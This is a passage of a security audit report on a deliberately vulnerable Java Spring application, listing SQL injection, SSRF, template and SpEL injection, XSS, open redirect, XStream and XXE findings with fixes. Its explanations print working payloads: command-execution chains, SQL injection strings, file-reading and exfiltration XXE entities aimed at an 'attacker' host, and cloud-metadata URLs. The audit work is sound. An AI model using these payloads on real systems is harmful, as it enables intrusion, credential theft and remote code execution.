- **Explanation**: Same defect in the `like '%...%'` mapper: user input is interpolated into the LIKE clause instead of being bound as a parameter (`username=%' or 1=1--` closes the literal and makes the predicate always true). This yields unauthenticated bulk disclosure of the user table and, via UNION-based injection, arbitrary tables.

### [HIGH] SQL Injection via unvalidated ORDER BY column parameter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/orderby/vuln03")
    public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(sort);
    }
```
- **Explanation**: The `sort` value is injected into the `ORDER BY` clause, where identifiers cannot be bound with a placeholder. Payloads such as `sort=id desc--` (documented) or `sort=(case when (select substring(password,1,1) from users limit 1)='a' then id else username end)` allow boolean/error-based extraction of arbitrary column data, bypassing the WHERE clause entirely.

### [MEDIUM] Weak blacklist filtering of ORDER BY injection sink
- **File**: `src/main/java/org/joychou/controller/SQLI.java:242`
- **CWE**: CWE-184 / CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/orderby/sec04")
    public List<User> mybatisOrderBySec04(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(SecurityUtil.sqlFilter(sort));
    }
```
- **Explanation**: User input is still routed into the same injectable `ORDER BY` mapper method and only "sanitized" by a blacklist-style filter. Blacklist filters on an identifier position are routinely bypassed (encoding/whitespace/comment tricks, alternative expressions, functions not on the blocklist), so the endpoint remains exposed to blind ORDER BY injection. The safe pattern here is a strict allow-list of sortable column names (or an enum/mapping), not filtering.

### [MEDIUM] Database credentials and password hashes disclosed to unauthenticated callers
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```java
                String res_name = rs.getString("username");
                String res_pwd = rs.getString("password");
                String info = String.format("%s: %s\n", res_name, res_pwd);
                result.append(info);
                logger.info(info);
```
- **Explanation**: Both the JDBC handlers (`/sqli/jdbc/vuln`, `/sqli/jdbc/sec`, `/sqli/jdbc/ps/vuln`) build a response containing every matched user's `password` column and return it directly to the client, with no authentication or authorization check on the `@RequestMapping("/sqli/**")` endpoints. The same secret material is additionally written to the application log (`logger.info(info)`), so credential material ends up in log files/log aggregation as well. Anyone able to reach the endpoint (amplified by the injection above) harvests valid credentials for offline cracking or direct login.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated SSRF via `URL.openConnection()` in `/ssrf/urlConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:46`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection(url)` with **no scheme allow‑list, no host/IP validation and no SSRF hook**. `java.net.URL` handlers accept `http`, `https`, `file`, `jar`, `netdoc`, `ftp`, so an attacker can reach internal-only services (`http://127.0.0.1:8080/...`, internal admin panels, cloud metadata `http://169.254.169.254/latest/meta-data/iam/security-credentials/`) and read local files (`file:///etc/passwd`, `jar:file:///etc/passwd!/`) because the response body is returned verbatim to the caller. This yields full internal-network pivoting and disclosure of credentials/secrets. The matching `/sec` variant exists precisely because this endpoint is unprotected.

### [CRITICAL] SSRF and arbitrary local file disclosure in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:127`
- **CWE**: CWE-918
- **Evidence**:
```java
        String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
        // download
        response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

        URL u = new URL(url);
        int length;
        byte[] bytes = new byte[1024];
        inputStream = u.openStream(); // send request
```
- **Explanation**: The attacker-controlled `url` is used to open a raw stream (`URL.openStream()`), which is then copied straight into the HTTP response. There is no protocol restriction and no SSRF hook. `?url=file:///etc/passwd` (or `netdoc:///etc/shadow`, `jar:...`) discloses arbitrary files readable by the JVM user, and `?url=http://169.254.169.254/...` or internal hosts turns this endpoint into a full read-SSRF proxy (internal port scanning, cloud credential theft). Additionally the user-supplied filename is written into the `Content-Disposition` response header without sanitising/encoding, allowing header-value/filename manipulation for the victim's browser.

### [HIGH] Unauthenticated SSRF via `HttpURLConnection` in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:89`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The URL is forwarded to `HttpURLConnection` with redirects followed by default and no validation, so the attacker can issue server-side requests to arbitrary internal endpoints and receive the response body. Internal firewalled services that are not reachable from the Internet (Redis, Elasticsearch, Jenkins, cloud metadata) can be read or attacked through this endpoint.

### [HIGH] Unauthenticated SSRF in `/ssrf/HttpSyncClients/vuln` (async HTTP client)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:267`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The request parameter is handed directly to the Apache HttpAsyncClient wrapper with no scheme/host checks and no SSRF hook, and the server-side response is echoed back. This is a full-read SSRF usable to enumerate and query internal-only HTTP services and metadata endpoints.

### [HIGH] Unauthenticated SSRF via `RestTemplate` in `/ssrf/restTemplate/vuln1` and `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:281`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }


    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: Both handlers build a `RestTemplate` request from the attacker-supplied `url` and return the fetched body. `vuln2` also follows redirects, so even a naive filter on the initial host can be bypassed with an external 302 to an internal address. Attackers can hit internal services/cloud metadata and read the responses.

### [HIGH] Unauthenticated SSRF via Hutool `HttpUtil.get()` in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:300`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL parameter is fetched directly by `cn.hutool.http.HttpUtil.get()` and the response is returned to the caller. Hutool's HTTP client follows redirects for `GET` by default, so redirect-based bypasses of any outer filter are possible, and the endpoint can be used to scan/attack internal hosts and read cloud instance metadata.

### [HIGH] DNS-rebinding / TOCTOU bypass in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:311`
- **CWE**: CWE-367
- **Evidence**:
```java
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
```
- **Explanation**: The protection resolves/validates the hostname once and then performs a **second, independent resolution** inside `HttpUtil.get()`. An attacker controls an authoritative DNS server that returns a benign public IP for the first lookup and `127.0.0.1` / `169.254.169.254` for the second (TTL of 0), defeating the SSRF check entirely and reaching internal services. The check is also host-only, so `@`/`#`/redirect tricks and IPv6 or alternate encodings of loopback/private ranges are not re-validated at connect time. In addition, `Security.setProperty("networkaddress.cache.negative.ttl","0")` mutates JVM-wide resolver caching on every request, disabling negative DNS caching for the whole application — an attacker can trivially trigger thousands of failed lookups to amplify outbound DNS traffic (DoS) while making the rebinding window permanent.

### [MEDIUM] Internal exception details reflected to the attacker in SSRF endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:62`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (SSRFException | IOException e) {
            return e.getMessage();
        } finally {
```
- **Explanation**: The same pattern (`return e.getMessage();`) is repeated at lines 62, 80, 103, 159, 175, 194, 214 and 233. Connection failures return raw messages containing resolved hostnames/IPs, port states, DNS errors and internal hostnames. This gives an unauthenticated attacker an oracle to map the internal network (open vs. closed ports, internal DNS names, reachable ranges) and leaks implementation details useful for further attacks.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (Velocity) leads to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **File**: `src/main/java/org/joychou/controller/SSTI.java:27`
- **CWE**: CWE-94 (CWE-1336: Injection of Template Engine Code Snippet)
- **Evidence**:
```
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
- **Explanation**: The `template` request parameter is taken directly from the HTTP query string and passed as the *template body* to `Velocity.evaluate(...)` without any sanitization, allow‑listing, or sandboxing. Velocity templates can traverse the object graph from any context variable using `$var.getClass()`, so an attacker can reach arbitrary Java classes and execute OS commands. The controller's own Javadoc documents the working exploit:

  `GET /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("open -a Calculator")`

  Because `Velocity` also exposes `$doc`/class-loader style chains (e.g. `$sb.getClass().forName("java.lang.ProcessBuilder")` or `Class.forName(...).getDeclaredConstructor(...).newInstance(...)`), an attacker can read/write files, exfiltrate the application's environment (DB credentials in `application.properties`), pivot into the internal network, or spawn a reverse shell — full RCE with the privileges of the JVM process. There is no authentication or authorization on the `/ssti/**` endpoint, so any unauthenticated remote user can trigger this. The fix is to never evaluate user input as a template: pass user data only into the `VelocityContext` and keep templates as fixed, server-side resources (or use logic-less template engines such as Mustache/Handlebars with `auto-escape` enabled).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution (unrestricted evaluation context)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` request parameter is bound directly from the HTTP request and is passed unmodified to `SpelExpressionParser.parseExpression(...)` and then evaluated with the default `StandardEvaluationContext` (implicit when `getValue()` is called without a context). `StandardEvaluationContext` fully supports type references, constructors and bean references, so an attacker can submit an arbitrary expression such as `T(java.lang.Runtime).getRuntime().exec('...')` (as documented in the class comment) or `new java.util.Scanner(new java.io.File('/etc/passwd')).useDelimiter('\\A').next()` to read files, or use `T(org.springframework.context.support.ClassPathXmlApplicationContext)` / `#{...}` chains for full remote command execution on the server. The endpoint has no authentication/authorization check, so any unauthenticated remote attacker achieves RCE and complete host compromise.

### [CRITICAL] SpEL Template Injection leading to Remote Code Execution (TemplateParserContext with StandardEvaluationContext)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: Attacker-controlled `value` is parsed as a SpEL *template* and evaluated against a `StandardEvaluationContext`, which grants access to Java types, static methods and constructors. Wrapping the payload in the template delimiters (`#{ ... }`) — e.g. `#{T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','id'})}` or `#{new java.io.File('/etc/passwd')}` — executes arbitrary code / reads arbitrary files on the host, and the result is reflected in the HTTP response, giving trivially verifiable unauthenticated RCE. The mapping is an open `@RequestMapping` (all HTTP methods) with no access control.

*Note*: the sibling handler `spel_sec` correctly mitigates this by using `SimpleEvaluationContext.forReadOnlyDataBinding()` (no type references, constructors, or bean references), which is not itself a vulnerability.

## src/main/java/org/joychou/controller/URLRedirect.java

### [MEDIUM] Open Redirect via Spring `redirect:` view prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` request parameter is concatenated straight into the Spring `redirect:` view prefix with no validation or whitelist check. An attacker crafts a link such as `http://host/urlRedirect/redirect?url=https://evil.com` (or `//evil.com`, `https://evil.com/%2f..`); the application issues a 302 whose `Location` header points to the attacker-controlled host. Because the redirect originates from a trusted domain, it is highly effective for phishing and for stealing tokens/authorization codes when this endpoint is used in an OAuth/SSO or "return-to" flow (the trusted origin also lets the attacker read/steal anything the victim types on the landing page after a single login step).

### [MEDIUM] Open Redirect via unsanitized `Location` header (301)
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
```
- **Explanation**: The raw `url` parameter is copied into the `Location` response header and a 301 status is returned, so `GET /urlRedirect/setHeader?url=https://evil.com` bounces the victim to an arbitrary site from a trusted origin. The 301 (permanent) status is worse than 302: browsers/servers cache the mapping, so the attacker can persistently poison the victim's cache for that path. This also enables credential/token theft and cookie-scoping attacks (`//evil.com` protocol-relative targets bypass naive prefix filters).

### [MEDIUM] Open Redirect via `HttpServletResponse.sendRedirect` with unvalidated parameter
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `/urlRedirect/sendRedirect?url=...` passes the user-supplied value directly to `sendRedirect()` with no whitelist. An attacker sends a victim `http://host/urlRedirect/sendRedirect?url=https://evil.com` (or `https://evil.com/#legit.example.com`) and the browser navigates to the attacker host while the address bar initially shows the trusted domain. Note the secure variant at `/sendRedirect/sec` exists, so this endpoint is an inconsistent, unprotected copy of the same logic.

### [LOW] User-controlled request dispatch path in `forward`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```
        String url = request.getParameter("url");
        RequestDispatcher rd = request.getRequestDispatcher(url);
```
- **Explanation**: The `url` parameter is handed to `getRequestDispatcher()` without normalizing/validating it or restricting it to an allow-list of internal paths. The value is not required to start with `/`, and `..` segments plus container-specific normalization differences (e.g. `/forward?url=/WEB-INF/...`, `/forward?url=/..;/WEB-INF/web.xml`) can cause the request to be dispatched to internal resources or to endpoints that are normally unreachable/unprotected, allowing disclosure of configuration/source or bypass of path-based access rules. The `catch (Exception e) { e.printStackTrace(); }` also swallows failures silently, making abuse harder to detect. Restrict the dispatch to an explicit whitelist of relative, canonicalized paths.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS) in `/xss/reflect`
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is written directly into the HTTP response body with no HTML-encoding, escaping, or `Content-Type` hardening. If the response is rendered as HTML by the browser (e.g. when the client requests `text/html`, or when Spring's content negotiation/`StringHttpMessageConverter` emits `text/html`, which is common with `Accept` headers such as `text/html,application/xhtml+xml`), a victim can be lured to `http://host/xss/reflect?xss=<script>alert(document.cookie)</script>`. The injected script executes in the origin of the application, allowing session/cookie theft, CSRF-token theft, defacement, arbitrary actions performed as the victim, or keylogging. No authentication or CSRF token is required, so any crafted link is exploitable.

### [HIGH] Stored Cross-Site Scripting via unescaped cookie value reflected by `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: User input is stored verbatim in the `xss` cookie and later echoed back unescaped by `/xss/stored/show` (line 57-58), creating a persistence channel for the payload. Because the cookie is stored client-side, the payload survives across requests and can be delivered to the victim (by forcing the cookie via a sibling subdomain, an XSS elsewhere, or by hosting the same `Set-Cookie` from a `?xss=` link). When the victim then loads `/xss/stored/show`, the payload is executed in the application origin, yielding script execution, cookie/token theft, and actions on behalf of the victim. The sink at line 57-58 (`return xss;` for `@CookieValue("xss")`) reflects the stored payload without any encoding.

### [MEDIUM] Session-relevant cookie set without `HttpOnly`/`Secure` flags
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
- **Explanation**: The cookie is created with default attributes only: `HttpOnly` is not set and `Secure` is not set, and no `SameSite` is applied. As a result the cookie is readable by any JavaScript running on the origin (so any XSS or third-party script can exfiltrate it via `document.cookie`) and it is transmitted over cleartext HTTP, where it can be intercepted on the network or set by a MITM. Combined with the unescaped reflection sink above, this makes cookie theft trivial and also allows the cookie to be pinned/overwritten by an attacker on an unsecured channel.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unrestricted XStream Deserialization of Attacker-Controlled XML → Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:29`
- **CWE**: CWE-502
- **Evidence**:
```
    @PostMapping("/xstream")
    public String parseXml(HttpServletRequest request) throws Exception {
        String xml = WebUtils.getRequestBody(request);
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
        return "xstream";
    }
```
- **Explanation**: The endpoint reads the raw HTTP request body and passes it directly to `XStream.fromXML()` with **no type restrictions whatsoever** — `addPermission(AnyTypePermission.ANY)` explicitly whitelists *every* class, defeating the default security framework introduced in XStream 1.4.7+. Because untrusted XML is deserialized into arbitrary object graphs, an attacker can send a crafted XML document that instantiates a gadget-chain class present on the classpath (e.g. `com.sun.rowset.JdbcRowSetImpl` for JNDI/LDAP lookup leading to remote class loading, `java.awt.image.BufferedImage`/`ProcessBuilder`/`java.lang.Runtime`-style handlers, or Spring/BeanShell/ commons-collections converters) to execute arbitrary commands in the context of the JVM, achieve JNDI injection, SSRF, or read/write local files. The endpoint is `@PostMapping("/xstream")` and is not annotated with any authentication or access-control check, so it is reachable by any unauthenticated client that can reach the service (only requiring `Content-Type: application/xml` per the code comment). Impact: full remote code execution and complete host/application compromise.

Fix: never deserialize untrusted XML with XStream. If it must be supported, upgrade to a current XStream release, remove `AnyTypePermission.ANY`, and enforce a strict `XStream.allowTypesByRegExp(...)`/`addPermission(new NoTypePermission...)` allowlist of concrete, safe DTO classes (plus `DomDriver` with an external-entity-safe XML reader to avoid XXE).

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XXE with response reflection in `/xxe/DocumentBuilder/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
        DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
        DocumentBuilder db = dbf.newDocumentBuilder();
        InputSource is = new InputSource(request.getInputStream());
        Document document = db.parse(is);  // parse xml

        // 遍历xml节点name和value
        StringBuilder buf = new StringBuilder();
        NodeList rootNodeList = document.getChildNodes();
        ...
            buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
        ...
        return buf.toString();
```
- **Explanation**: `DocumentBuilderFactory` is created with no security features set (`disallow-doctype-decl`, `external-general-entities`, `external-parameter-entities` all left at defaults), so an attacker-supplied DOCTYPE with an external ENTITY is resolved. Because the parsed node text is echoed back in the HTTP response, this is a fully in-band XXE: a request such as `<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r><a>&x;</a></r>` returns the contents of local files (credentials, `/proc/self/environ`, source code). The attacker can also point the entity at an internal URL for SSRF/port scanning against services reachable only from the server.

### [HIGH] XXE in `/xxe/xmlReader/vuln` (SAX XMLReader)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
        XMLReader xmlReader = XMLReaderFactory.createXMLReader();
        xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The raw request body is parsed by an `XMLReader` created via `XMLReaderFactory` with no hardening features (the `/sec` variant shows the required `setFeature` calls, which are absent here). External general/parameter entities are resolved, enabling file disclosure and OOB (out-of-band) exfiltration via a parameter entity plus an external DTD on an attacker-controlled server. Blind, but fully exploitable for data theft and SSRF.

### [HIGH] XXE in `/xxe/SAXBuilder/vuln` (JDOM2)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
        SAXBuilder builder = new SAXBuilder();
        // org.jdom2.Document document
        builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: A default JDOM2 `SAXBuilder` parses untrusted XML with DTD/external entity processing enabled. An attacker posts a document with an external entity referencing `file://`, an internal host, or an attacker DTD; entity values are resolved server side, giving local file read (and blind OOB exfiltration/SSRF). Contrast with `/SAXBuilder/sec`, which disables the dangerous features.

### [HIGH] XXE in `/xxe/SAXReader/vuln` (dom4j)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
        SAXReader reader = new SAXReader();
        // org.dom4j.Document document
        reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` is instantiated without `disallow-doctype-decl` / external entity restrictions, so external entities in the attacker-controlled POST body are dereferenced. This allows reading arbitrary files accessible to the JVM and SSRF against internal endpoints (blind/exfiltration via external DTD).

### [HIGH] XXE in `/xxe/SAXParser/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
        SAXParserFactory spf = SAXParserFactory.newInstance();
        SAXParser parser = spf.newSAXParser();
        parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory` is used with default settings (no `setFeature` hardening, unlike `/SAXParser/sec`). An attacker-controlled DOCTYPE with external entities is resolved by the parser, allowing local file disclosure and OOB data exfiltration/SSRF from untrusted request input.

### [HIGH] XXE in `/xxe/Digester/vuln` (Apache Commons Digester)
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
        Digester digester = new Digester();
        digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Commons Digester parses the raw request body with its default (insecure) SAX configuration, resolving external general/parameter entities. An attacker can read local files and perform SSRF; the `/Digester/sec` variant demonstrates that the features were simply not disabled here.

### [HIGH] XXE in `/xxe/XMLReader/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
        SAXParserFactory spf = SAXParserFactory.newInstance();
        SAXParser saxParser = spf.newSAXParser();
        XMLReader xmlReader = saxParser.getXMLReader();
        xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from a default `SAXParserFactory` has no entity restrictions applied before parsing untrusted input, so external DTD/entity references in the request body are processed. This yields file read and blind OOB exfiltration/SSRF (the `/XMLReader/sec` handler applies the safe features; this one does not).

### [HIGH] XInclude-based file disclosure in `/xxe/DocumentBuilder/xinclude/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:293`
- **CWE**: CWE-611
- **Evidence**:
```java
        DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
        dbf.setXIncludeAware(true);   // 支持XInclude
        dbf.setNamespaceAware(true);  // 支持XInclude
        DocumentBuilder db = dbf.newDocumentBuilder();
        ...
        Document document = db.parse(is);  // parse xml
        NodeList rootNodeList = document.getChildNodes();
        response(rootNodeList);
```
- **Explanation**: XInclude processing is explicitly enabled and DTD/external-entity restrictions are absent. An attacker posts `<xi:include href="file:///etc/passwd" xmlns:xi="http://www.w3.org/2001/XInclude"/>` (with the DOCTYPE required by Xerces) and the included content is merged into the parsed document, then walked by `response()`. This is an in-band arbitrary file read / internal resource inclusion primitive independent of external entities.

### [HIGH] XXE via dom4j `DocumentHelper.parseText` in `/xxe/DocumentHelper/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
            String body = WebUtils.getRequestBody(req);
            DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText()` builds a SAXReader internally with entity processing enabled in dom4j < 2.1.1, so external entities declared in the request body are resolved. An attacker can read files/SSRF, or exfiltrate data through an external DTD (the code comment itself notes that disabling ENTITY / upgrading dom4j is the fix). Note the endpoint's exploitability depends on the dom4j version resolved by the build; with a vulnerable version present this is exploitable.

### [HIGH] XXE in Spring `@ProjectedPayload` XML deserialization (CVE-2018-1259) at `/xxe/xmlbeam/vuln`
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping(value = "/xmlbeam/vuln")
    HttpEntity<String> post(@RequestBody UserPayload user) {
        try {
            logger.info(user.toString());
            return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
        }
```
- **Explanation**: The handler binds an XML request body to a `@ProjectedPayload` interface (`@XBRead("//userName")`) using Spring Data's XML support. On Spring versions affected by CVE-2018-1259 (Spring Data Commons / xml-beam integration before the fix), the underlying XML parser does not disable DTDs/external entities, so a crafted `Content-Type: application/xml` body can trigger XXE and read local files or reach internal hosts. The value is then reflected into the response, turning it into an in-band file-read primitive.

### [LOW] Exception details disclosed to the client
- **File**: `src/main/java/org/joychou/controller/XXE.java:259`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
            e.printStackTrace();
            logger.error(e.toString());
            return e.toString();
        }
```
- **Explanation**: Unlike every other handler in this class (which returns a generic `"xxe except"`), this one returns `e.toString()` to the caller. Parser/IO exception messages can leak internal file paths, resolver behaviour and parser implementation details, which an attacker uses to confirm XXE and to tune file-read targets (e.g. distinguishing "file not found" from "permission denied").

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE in uploaded OOXML (.xlsx) parsed with vulnerable poi-ooxml version
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
    @PostMapping("/readxlsx")
    @ResponseBody
    public String ooxml_xxe(MultipartFile file) throws IOException {
        XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint takes an arbitrary user-supplied `MultipartFile` (no extension/MIME/size validation, no authentication) and hands its raw byte stream straight to `XSSFWorkbook`. The XLSX container is a ZIP of XML parts (`[Content_Types].xml`, `sharedStrings.xml`, `xl/worksheets/*.xml`), and with poi-ooxml <= 3.15 the underlying XML parser (`SAXHelper`/`XSSFReader`) has external-entity expansion enabled. An attacker builds a workbook whose `sharedStrings.xml` contains a DOCTYPE with an external entity, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`, and references `&xxe;` in a cell. Because the controller reflects every string cell value back in the HTTP response (`sbResult.append(cell.getStringCellValue())` at line 64, returned at line 73), the entity is resolved server-side and the content is printed to the attacker — full local file disclosure (credentials, keys, `/proc/self/environ`). Using `SYSTEM "http://internal-host:port/"` (or `ftp://`, `netdoc://`) entities turns it into a blind/semi-blind SSRF allowing scanning of internal networks and cloud metadata endpoints (169.254.169.254); a billion-laughs/entity-expansion payload additionally causes DoS (CWE-776). Remediation: upgrade poi-ooxml to 3.15+/current 5.x (secure parsing by default), restrict accepted file types/sizes, and require authentication on the upload endpoint.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) in xlsx-streamer file parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The controller accepts an arbitrary user-supplied `.xlsx` upload and hands its raw stream to `com.monitorjbl.xlsx.StreamingReader` (xlsx-streamer). Versions of xlsx-streamer below 2.1.0 do not disable external entity resolution in the SAX/`XMLReader` used to parse the OOXML parts (e.g. `xl/workbook.xml`, `[Content_Types].xml`, shared strings). An attacker therefore builds a workbook whose internal XML contains a DOCTYPE with an entity declaration such as `<!ENTITY % xxe SYSTEM "http://attacker/exfil">` or a direct `SYSTEM "file:///etc/passwd"` entity, and gets the server to resolve it. This yields:
  - Local file disclosure (reading `application.yml`, `/etc/passwd`, SSH keys from the server filesystem) since the parsed content flows back through the streaming parser's error/message handling;
  - SSRF / internal-network pivoting via `http://` or `ftp://` entity URIs (out-of-band or blind, as the request is made server-side);
  - Denial of service via entity-expansion ("billion laughs") / remote DTD fetch.

